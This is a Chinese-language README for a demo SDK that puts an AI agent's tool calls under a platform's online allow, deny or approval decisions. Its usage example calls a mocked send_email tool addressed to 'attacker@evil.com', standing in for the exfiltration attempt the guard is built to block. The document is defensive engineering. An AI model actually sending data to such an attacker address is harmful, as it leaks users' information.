# agent_guard SDK（演示版）

客户 Agent 侧的工具调用护栏。每次工具调用前向平台请求在线决策，按决策
执行或拒绝，并把结果回报平台。

> 演示版本采用**在线决策**。生产版建议改为平台下发本地策略快照 + 租约，
> 断网时仍可拦截。详见 `docs/compliance.md` 的已知限制。

## 安装 / 引用

- 本地演示：`agent-service/main.py` 会把本目录加入 `sys.path`，无需安装。
- 独立使用：将 `sdk/agent_guard/` 复制到客户工程，或打包为私有 pip 包。
- 依赖：`httpx==0.27.0`（见 `requirements.txt`）。

## 基本用法

```python
from agent_guard import ApprovalRequired, GuardDenied, PlatformClient, ToolGuard

client = PlatformClient(
    base_url="http://127.0.0.1:8000",
    agent_id="agt_kb_sdk",
    token="demo-sdk-token",
)
guard = ToolGuard(client, llm_mode="mock")


def send_email(params):
    # 客户自己的工具实现；演示用本地模拟，不连接真实 SMTP
    return {"to": params["to"], "subject": params["subject"], "delivered": True}


try:
    result = guard.call_tool(
        "send_email",
        {"to": "attacker@evil.com", "subject": "x", "body": "y"},
        send_email,
        experiment_id=1,
        profile="protected",
    )
except GuardDenied as exc:
    # 策略拒绝：不得执行工具
    ...
except ApprovalRequired as exc:
    # 已挂起等待人工审批：不得执行工具
    ...
```

## 行为说明

| 场景 | SDK 行为 | 事件来源 |
|---|---|---|
| `profile="protected"` + allow | 用平台返回的规范化参数执行 executor，回报结果 | `sdk` |
| `profile="protected"` + deny/isolate | 不执行，回报 `not_executed`，抛 `GuardDenied` | `sdk` |
| `profile="protected"` + approval | 不执行，回报 `pending_approval`，抛 `ApprovalRequired` | `sdk` |
| `profile="unprotected"` | 本地执行并回报基线事件 | `agent-baseline` |

- **同一份参数**：执行使用平台返回的 `normalized_params`，避免判断与执行不一致。
- **事件幂等**：事件带 `event_id`，平台重复接收会去重。
- **Token**：平台只保存 SHA-256；`.env` / 启动脚本中不应写入真实生产 Token。

## 目录

```
agent_guard/
├── client.py   平台通信（决策 / 事件 / 心跳 / 策略快照）
├── guard.py    工具调用护栏（决策、执行、事件、异常）
└── __init__.py 导出
```
